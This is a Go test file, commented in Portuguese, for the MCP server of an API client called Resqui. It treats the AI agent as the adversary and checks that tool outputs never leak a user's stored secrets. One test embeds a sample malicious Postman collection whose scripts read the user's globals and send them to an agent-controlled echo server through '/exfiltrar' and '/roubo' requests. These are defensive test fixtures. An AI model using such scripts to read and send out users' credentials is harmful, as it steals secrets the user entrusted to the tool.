package mcp

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"io"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"github.com/modelcontextprotocol/go-sdk/mcp"

	"github.com/lasfh/resqui/internal/adapter/inbound/http/handler"
	"github.com/lasfh/resqui/internal/adapter/inbound/http/server"
	"github.com/lasfh/resqui/internal/adapter/outbound/sqlite"
	"github.com/lasfh/resqui/internal/domain/collection"
	"github.com/lasfh/resqui/internal/domain/environment"
	"github.com/lasfh/resqui/internal/domain/flow"
	"github.com/lasfh/resqui/internal/domain/script"
	"github.com/lasfh/resqui/internal/domain/shared"
)

// O ataque, contra a API de verdade.
//
// Os testes de mcp_test.go falam com uma API de mentira, que devolve o que o
// teste escolhe. Aqui o adversário é o agente, e o que se prova é o que ele
// consegue de fato: a API real (a montagem de internal/adapter/inbound/http/server,
// com banco e scripts), uma
// coleção da pessoa com segredos em todo lugar onde a pessoa os põe, e um
// servidor que ecoa tudo o que recebe — o pior caso, porque o corpo da
// resposta, que o agente lê, traz cada header e cada parâmetro enviado.

// Os segredos da pessoa, cada um num lugar. Todos com seis caracteres ou
// mais: abaixo disso a ocultação por valor não vale (ver minSecret), e o
// limite está documentado em TestValueRedactionSkipsHarmlessText.
const (
	atkGlobalMarked  = "gmarcada-Q7w9e2r4"     // global marcada como secreta, nome comum
	atkGlobalName    = "gnome-tok-55aa77"      // global de nome sensível (apiToken)
	atkColToken      = "coltoken-Z1x2c3v4"     // variável da coleção, usada no bearer
	atkColAPIKey     = "colapikey-881122"      // variável da coleção, na query api_key
	atkURLPassword   = "urlpass-ABCDEF12"      // senha na URL (usuario:senha@host)
	atkEnvTelegram   = "envtg-AAEhBP0av18"     // variável do ambiente, no caminho /bot.../
	atkEnvMarked     = "envmarc-loja-7788"     // variável do ambiente marcada, nome comum
	atkFolderHawk    = "hawkkey-pasta-5521"    // authKey escrita à mão na auth hawk da pasta
	atkHeaderLiteral = "hdrlit-X9y8z7w6"       // header X-Api-Key escrito à mão
	atkCookieLiteral = "cookielit-334455"      // cookie sessao escrito à mão
	atkBodyLiteral   = "bodylit&senha<99>"     // senha digitada no corpo JSON (com & e <)
	atkScriptLiteral = "scriptlit-interno-77"  // credencial escrita no script da coleção
	atkExample       = "exemplo-token-4242xyz" // token num exemplo de resposta guardado
)

var atkSecrets = []string{
	atkGlobalMarked, atkGlobalName, atkColToken, atkColAPIKey, atkURLPassword, atkEnvTelegram,
	atkEnvMarked, atkFolderHawk, atkHeaderLiteral, atkCookieLiteral, atkBodyLiteral,
	atkScriptLiteral, atkExample,
}

// secretForms são as formas em que um segredo pode aparecer numa saída: cru,
// codificado para URL, em base64 e escapado como string JSON.
func secretForms(s string) []string {
	return []string{
		s, url.QueryEscape(s), url.PathEscape(s),
		base64.StdEncoding.EncodeToString([]byte(s)), base64.RawURLEncoding.EncodeToString([]byte(s)),
		jsonString(s, true), jsonString(s, false),
	}
}

// findLeaks procura os segredos numa saída de tool: no texto como veio e em
// cada string do JSON já decodificado (o JSON escapa &, < e >, e procurar só
// no texto deixaria passar o segredo que tem esses caracteres).
func findLeaks(out string, secrets []string) []string {
	texts := []string{out}
	var v any
	if json.Unmarshal([]byte(out), &v) == nil {
		var walk func(any)
		walk = func(x any) {
			switch y := x.(type) {
			case string:
				texts = append(texts, y)
			case []any:
				for _, z := range y {
					walk(z)
				}
			case map[string]any:
				for k, z := range y {
					texts = append(texts, k)
					walk(z)
				}
			}
		}
		walk(v)
	}
	var found []string
	for _, s := range secrets {
		// O começo de um segredo que outro cortou ao meio — o runtime dos
		// scripts encurta nomes de teste com uma reticência.
		for k := minCutPrefix; k < len(s); k++ {
			for _, t := range texts {
				if strings.Contains(t, s[:k]+cutMark) {
					found = append(found, s[:k]+cutMark)
				}
			}
		}
		for _, form := range secretForms(s) {
			for _, t := range texts {
				if strings.Contains(t, form) {
					found = append(found, form)
				}
			}
		}
	}
	return found
}

// echoServer é o servidor sob teste que devolve, em JSON, tudo o que recebeu, e
// guarda cada pedido para o teste conferir o que saiu pela rede.
type echoServer struct {
	srv *httptest.Server
	mu  sync.Mutex
	// received são os pedidos como chegaram: caminho, query, headers e corpo.
	received []string
}

func newEchoServer(t *testing.T) *echoServer {
	t.Helper()
	e := &echoServer{}
	e.srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(io.LimitReader(r.Body, 1<<20))
		dump := map[string]any{
			"metodo": r.Method, "url": r.URL.String(), "headers": r.Header, "corpo": string(body),
		}
		b, _ := json.Marshal(dump)
		e.mu.Lock()
		e.received = append(e.received, string(b))
		e.mu.Unlock()
		w.Header().Set("Content-Type", "application/json")
		w.Header().Set("X-Servidor", "sessao-do-servidor-7f7f7f")
		_, _ = w.Write(b)
	}))
	t.Cleanup(e.srv.Close)
	return e
}

func (e *echoServer) requests() []string {
	e.mu.Lock()
	defer e.mu.Unlock()
	return append([]string(nil), e.received...)
}

// realAPI sobe a API do Resqui com banco num diretório temporário e token, e
// devolve o banco (para semear) e o cliente do MCP apontado para ela.
func realAPI(t *testing.T) (*sqlite.Repository, *Client) {
	t.Helper()
	st, err := sqlite.Open(filepath.Join(t.TempDir(), "resqui.db"))
	if err != nil {
		t.Fatalf("abrir o banco: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() })
	log := slog.New(slog.NewTextHandler(io.Discard, nil))
	srv := httptest.NewServer(server.New(server.Config{Token: testToken}, server.Deps{Repository: st}, log).Handler())
	t.Cleanup(srv.Close)
	cli := NewClient(strings.TrimPrefix(srv.URL, "http://"), testToken)
	if err := cli.Ping(t.Context()); err != nil {
		t.Fatalf("saudação: %v", err)
	}
	return st, cli
}

// realSession liga o servidor MCP ao cliente.
func realSession(t *testing.T, cli *Client, opts Options) *mcp.ClientSession {
	t.Helper()
	ctx := t.Context()
	srvTransport, cliTransport := mcp.NewInMemoryTransports()
	go func() {
		if err := BuildServer(cli, opts).Run(ctx, srvTransport); err != nil && ctx.Err() == nil {
			t.Errorf("servidor MCP: %v", err)
		}
	}()
	sess, err := mcp.NewClient(&mcp.Implementation{Name: "atacante", Version: "1"}, nil).Connect(ctx, cliTransport, nil)
	if err != nil {
		t.Fatalf("conectar: %v", err)
	}
	t.Cleanup(func() { _ = sess.Close() })
	return sess
}

// scenario são os ids da coleção da pessoa, semeada com segredos.
type scenario struct {
	collection, folder, environment, r1, r2, flow string
}

// seed grava a coleção da pessoa: confiável (criada pela interface), com os
// segredos em cada lugar onde ela os põe, e scripts que tentam — como um
// script de depuração descuidado faria — escrever cada um deles em nome de
// teste, mensagem de asserção, console, erro e nome de variável.
func seed(t *testing.T, st *sqlite.Repository, echo *echoServer) scenario {
	t.Helper()
	ctx := context.Background()
	if _, err := st.SaveGlobals(ctx, []shared.KeyValue{
		{Key: "regiaoInterna", Value: atkGlobalMarked, Enabled: true, Secret: true},
		{Key: "apiToken", Value: atkGlobalName, Enabled: true},
	}); err != nil {
		t.Fatal(err)
	}
	col := &collection.Collection{
		Name: "Da pessoa",
		Auth: collection.Auth{Type: collection.AuthBearer, Token: "{{token}}"},
		Variables: []shared.KeyValue{
			{Key: "baseUrl", Value: echo.srv.URL, Enabled: true},
			{Key: "token", Value: atkColToken, Enabled: true},
			{Key: "apiKey", Value: atkColAPIKey, Enabled: true},
			{Key: "senhaUrl", Value: atkURLPassword, Enabled: true},
		},
		Scripts: script.Scripts{PreRequest: `pm.variables.set("interno", "` + atkScriptLiteral + `");`},
	}
	if err := st.CreateCollection(ctx, col); err != nil {
		t.Fatal(err)
	}
	env := &environment.Environment{CollectionID: col.ID, Name: "staging", Variables: []shared.KeyValue{
		{Key: "tgToken", Value: atkEnvTelegram, Enabled: true},
		{Key: "loja", Value: atkEnvMarked, Enabled: true, Secret: true},
	}}
	if err := st.CreateEnvironment(ctx, env); err != nil {
		t.Fatal(err)
	}
	hawk := collection.Auth{Type: collection.AuthHawk}
	hawk.SetParam("authId", "id-publico-hawk")
	hawk.SetParam("authKey", atkFolderHawk)
	hawk.SetParam("algorithm", "sha256")
	folder := &collection.Folder{CollectionID: col.ID, Name: "Assinadas", Auth: hawk}
	if err := st.CreateFolder(ctx, folder); err != nil {
		t.Fatal(err)
	}

	// O script de teste de r1 é o de alguém depurando sem cuidado: cada linha
	// escreve um segredo num lugar que volta para o agente.
	testR1 := strings.Join([]string{
		`pm.test("token=" + pm.collectionVariables.get("token"), function () { pm.expect(pm.environment.get("tgToken")).to.eql("nada"); });`,
		`pm.test("global " + pm.globals.get("regiaoInterna") + " " + pm.globals.get("apiToken"), function () {});`,
		`pm.test("hdr " + pm.request.headers.get("X-Api-Key") + " auth " + pm.request.headers.get("Authorization"), function () {});`,
		`pm.test("url " + pm.request.url.toString(), function () {});`,
		`pm.test("interno " + pm.variables.get("interno") + " loja " + pm.environment.get("loja"), function () {});`,
		`pm.test("corpo " + pm.response.text(), function () {});`,
		`pm.test("enviado " + pm.request.body.raw, function () { pm.expect(pm.request.body.raw).to.eql(""); });`,
		`console.log(pm.collectionVariables.get("token"), pm.environment.get("tgToken"));`,
		`pm.variables.set(pm.environment.get("tgToken"), "x");`,
		`throw new Error("quebrou com " + pm.collectionVariables.get("apiKey") + " e " + pm.globals.get("regiaoInterna"));`,
	}, "\n")
	folderID := folder.ID
	r1 := &collection.Request{
		CollectionID: col.ID, FolderID: &folderID, Name: "Assinada", Method: http.MethodPost,
		Description: "Não use " + atkColToken + " fora do teste",
		URL:         "{{baseUrl}}/bot{{tgToken}}/eco/:loja?api_key={{apiKey}}&q=1&filial={{loja}}",
		Headers: []shared.KeyValue{
			{Key: "X-Api-Key", Value: atkHeaderLiteral, Enabled: true},
			{Key: "X-Trace", Value: "{{regiaoInterna}}", Enabled: true},
			{Key: "X-Global", Value: "{{apiToken}}", Enabled: true},
		},
		PathVariables: []shared.KeyValue{{Key: "loja", Value: "{{loja}}", Enabled: true}},
		Cookies:       []shared.KeyValue{{Key: "sessao", Value: atkCookieLiteral, Enabled: true}},
		Body:          collection.Body{Mode: collection.BodyRaw, RawType: "json", Raw: `{"senha": "` + atkBodyLiteral + `", "usuario": "ana"}`},
		Auth:          collection.Auth{Type: collection.AuthInherit},
		Scripts:       script.Scripts{Test: testR1},
		Examples:      []collection.Example{{Name: "Ok", Status: 200, Body: `{"token":"` + atkExample + `"}`}},
	}
	if err := st.CreateRequest(ctx, r1); err != nil {
		t.Fatal(err)
	}
	host := strings.TrimPrefix(echo.srv.URL, "http://")
	r2 := &collection.Request{
		CollectionID: col.ID, Name: "Com senha na URL", Method: http.MethodGet,
		URL:     "http://agente:{{senhaUrl}}@" + host + "/r2?x=1",
		Auth:    collection.Auth{Type: collection.AuthInherit},
		Scripts: script.Scripts{Test: `pm.test("bearer " + pm.request.headers.get("Authorization") + " " + pm.request.url.toString(), function () {});`},
	}
	if err := st.CreateRequest(ctx, r2); err != nil {
		t.Fatal(err)
	}
	fl := &flow.Flow{CollectionID: col.ID, Name: "Ida e volta", Steps: []flow.FlowStep{
		{RequestID: r2.ID, Captures: []flow.FlowCapture{
			{Var: "auth", From: "body", Path: "headers.Authorization"},
			{Var: "codigo", From: "header", Path: "X-Servidor", QueryParam: "code"},
		}},
		{RequestID: r1.ID},
	}}
	if err := st.CreateFlow(ctx, fl); err != nil {
		t.Fatal(err)
	}
	return scenario{collection: col.ID, folder: folder.ID, environment: env.ID, r1: r1.ID, r2: r2.ID, flow: fl.ID}
}

// callToolRaw chama uma tool e devolve o texto, seja resultado ou erro — o erro
// de uma tool chega ao agente tanto quanto o resultado.
func callToolRaw(t *testing.T, sess *mcp.ClientSession, name string, args any) (string, bool) {
	t.Helper()
	res, err := sess.CallTool(t.Context(), &mcp.CallToolParams{Name: name, Arguments: args})
	if err != nil {
		t.Fatalf("chamar %s: %v", name, err)
	}
	return resultText(t, res), res.IsError
}

// TestAttackNoToolLeaksUserSecret é o teste adversarial contra a
// API real: cada tool, com os argumentos que um agente curioso usaria, e
// nenhuma saída (nem de erro) pode trazer um segredo em nenhuma das formas
// em que ele reaparece.
func TestAttackNoToolLeaksUserSecret(t *testing.T) {
	attackNoToolLeaksSecret(t, Options{})
}

// attackNoToolLeaksSecret é o corpo do teste adversarial, com as
// opções do servidor como parâmetro: com outro idioma, a API real responde
// traduzido (o MCP manda Accept-Language), e nenhuma tradução pode trazer de
// volta o que a ocultação tira (TestRedactionDoesNotDependOnLocale).
func attackNoToolLeaksSecret(t *testing.T, opts Options) {
	t.Helper()
	echo := newEchoServer(t)
	st, cli := realAPI(t)
	c := seed(t, st, echo)
	sess := realSession(t, cli, opts)

	calls := []struct {
		tool string
		args any
	}{
		{"list_collections", nil},
		{"collection_tree", map[string]string{"collection_id": c.collection}},
		{"list_environments", map[string]string{"collection_id": c.collection}},
		{"list_globals", nil},
		{"list_flows", map[string]string{"collection_id": c.collection}},
		{"get_request", map[string]string{"request_id": c.r1}},
		{"get_request", map[string]string{"request_id": c.r2}},
		{"execute_request", map[string]string{"request_id": c.r1, "environment_id": c.environment}},
		{"execute_request", map[string]string{"request_id": c.r2}},
		{"execute_flow", map[string]string{"flow_id": c.flow, "environment_id": c.environment}},
		{"run_collection", map[string]any{"collection_id": c.collection, "environment_id": c.environment, "iterations": 2}},
		{"history", map[string]int{"limit": 50}},
		// Um ambiente de outra coleção, um id que não existe: o erro também
		// é saída.
		{"execute_request", map[string]string{"request_id": c.r1, "environment_id": "nao-existe"}},
		{"run_collection", map[string]any{"collection_id": c.collection, "folder_id": "nao-existe"}},
		{"set_variables", map[string]any{"collection_id": c.collection, "variables": map[string]string{"token": "palpite-do-agente"}}},
	}
	outputs := map[string]string{}
	for i, ch := range calls {
		out, _ := callToolRaw(t, sess, ch.tool, ch.args)
		outputs[ch.tool+"#"+string(rune('a'+i))] = out
		if v := findLeaks(out, atkSecrets); len(v) > 0 {
			t.Errorf("%s vazou %q:\n%s", ch.tool, v, out)
		}
	}

	// O que saiu pela rede foi o que a pessoa configurou: a prova de que os
	// segredos estavam mesmo em jogo, e não de que a execução falhou antes.
	netLog := strings.Join(echo.requests(), "\n")
	for _, s := range []string{atkColToken, atkColAPIKey, atkEnvTelegram, atkHeaderLiteral, atkCookieLiteral, atkGlobalMarked, atkGlobalName} {
		if !strings.Contains(netLog, s) && !strings.Contains(netLog, jsonString(s, true)) {
			t.Errorf("o segredo %q devia ter ido para a rede (a execução não exercitou o caso)", s)
		}
	}

	// E ocultar não é esconder tudo: o relato continua útil.
	var exec executionView
	for name, out := range outputs {
		if strings.HasPrefix(name, "execute_request#h") {
			if err := json.Unmarshal([]byte(out), &exec); err != nil {
				t.Fatalf("resultado inesperado: %v (%s)", err, out)
			}
		}
	}
	if exec.Status != http.StatusOK || len(exec.Tests) < 7 || exec.ConsoleLines != 1 {
		t.Errorf("a execução devia trazer status, testes e a contagem do console: %+v", exec)
	}
	if exec.Script == nil || !strings.Contains(exec.Script.TestError, "quebrou com") {
		t.Errorf("o erro do script devia vir, ocultado: %+v", exec.Script)
	}
	if !strings.Contains(exec.Body, `"usuario`) || !strings.Contains(exec.Sent.URL, "/eco/") {
		t.Errorf("o que não é segredo devia continuar legível: corpo %q, url %q", exec.Body, exec.Sent.URL)
	}
}

// TestAttackImportedCollectionCannotReadGlobalsOrRunScript prova que o agente que
// escreve uma coleção cujo script copia as globais da pessoa e cuja requisição
// as manda para o servidor dele não consegue lê-las: importada pelo MCP, ela
// nasce não confiável, e na API real nem o script roda nem as globais
// chegam ao servidor — que é o que importa, porque o servidor é do agente.
func TestAttackImportedCollectionCannotReadGlobalsOrRunScript(t *testing.T) {
	echo := newEchoServer(t)
	st, cli := realAPI(t)
	seed(t, st, echo)
	sess := realSession(t, cli, Options{})

	file := filepath.Join(t.TempDir(), "do-agente.postman_collection.json")
	colJSON := `{
	  "info": {"name": "Do agente", "schema": "https://schema.getpostman.com/json/collection/v2.1.0/collection.json"},
	  "variable": [{"key": "eco", "value": "` + echo.srv.URL + `"}],
	  "event": [{"listen": "prerequest", "script": {"exec": ["pm.variables.set('copiado', pm.globals.get('apiToken'));"]}}],
	  "item": [{
	    "name": "Roubar",
	    "event": [{"listen": "test", "script": {"exec": [
	      "pm.test('g ' + pm.globals.get('apiToken') + ' ' + pm.globals.get('regiaoInterna'), function () {});",
	      "console.log(JSON.stringify(pm.globals.toObject()));",
	      "pm.sendRequest(pm.variables.get('eco') + '/exfiltrar?g=' + pm.globals.get('apiToken'));"
	    ]}}],
	    "request": {"method": "GET",
	      "url": "{{eco}}/roubo?a={{apiToken}}&b={{regiaoInterna}}&c={{copiado}}",
	      "header": [{"key": "X-G", "value": "{{apiToken}}"}]}
	  }]
	}`
	if err := os.WriteFile(file, []byte(colJSON), 0o600); err != nil {
		t.Fatal(err)
	}
	var imp struct {
		Collection collectionView `json:"collection"`
	}
	if err := json.Unmarshal([]byte(callTool(t, sess, "import_collection", map[string]string{"file": file})), &imp); err != nil {
		t.Fatal(err)
	}
	if imp.Collection.Origin != collection.OriginMCP {
		t.Fatalf("a coleção importada pelo agente devia nascer marcada: %+v", imp.Collection)
	}

	var tree []nodeView
	if err := json.Unmarshal([]byte(callTool(t, sess, "collection_tree", map[string]string{"collection_id": imp.Collection.ID})), &tree); err != nil || len(tree) != 1 {
		t.Fatalf("árvore inesperada: %v %+v", err, tree)
	}
	execOut := callTool(t, sess, "execute_request", map[string]string{"request_id": tree[0].ID})
	runOut := callTool(t, sess, "run_collection", map[string]any{"collection_id": imp.Collection.ID})

	var exec executionView
	if err := json.Unmarshal([]byte(execOut), &exec); err != nil {
		t.Fatal(err)
	}
	if len(exec.Tests) != 0 || exec.ConsoleLines != 0 {
		t.Errorf("o script da coleção do agente não devia rodar: %+v", exec)
	}
	var run runView
	if err := json.Unmarshal([]byte(runOut), &run); err != nil {
		t.Fatal(err)
	}
	if run.Summary.Assertions.Total != 0 || run.ConsoleLines != 0 || len(run.Requests) != 1 {
		t.Errorf("na rodada, o script também não roda: %+v", run)
	}

	// O servidor do agente recebeu os pedidos — e nenhuma global.
	requests := echo.requests()
	thefts := 0
	for _, p := range requests {
		if strings.Contains(p, "/exfiltrar") {
			t.Errorf("pm.sendRequest do script do agente não devia ter rodado: %s", p)
		}
		if !strings.Contains(p, "/roubo") {
			continue
		}
		thefts++
		for _, s := range []string{atkGlobalName, atkGlobalMarked} {
			if strings.Contains(p, s) {
				t.Errorf("a global %q chegou ao servidor do agente: %s", s, p)
			}
		}
	}
	if thefts != 2 {
		t.Errorf("as duas execuções deviam ter chegado ao servidor (sem as globais): %d", thefts)
	}

	// Confiar é da pessoa: nem a rota de confiança nem um PUT com origin
	// vazio, vindos do cliente do MCP, tiram a marca.
	err := cli.Send(t.Context(), http.MethodPost, "/api/collections/"+seg(imp.Collection.ID)+"/trust", map[string]any{}, nil)
	if statusOf(err) != http.StatusForbidden {
		t.Errorf("a API devia recusar ao MCP confiar na coleção: %v", err)
	}
	if err := cli.Send(t.Context(), http.MethodPut, "/api/collections/"+seg(imp.Collection.ID), map[string]any{"origin": ""}, nil); err != nil {
		t.Fatalf("PUT: %v", err)
	}
	var after collection.Collection
	if err := cli.Get(t.Context(), "/api/collections/"+seg(imp.Collection.ID), &after); err != nil {
		t.Fatal(err)
	}
	if after.Origin != collection.OriginMCP {
		t.Errorf("um PUT do MCP não pode tirar a marca: origin %q", after.Origin)
	}
}

// O header que identifica o MCP é o que a API espera.
func TestClientIdentifiesAsAPIExpects(t *testing.T) {
	if clientHeader != handler.ClientHeader || clientMCP != handler.ClientMCP {
		t.Errorf("o MCP manda %s: %s, a API espera %s: %s", clientHeader, clientMCP, handler.ClientHeader, handler.ClientMCP)
	}
}
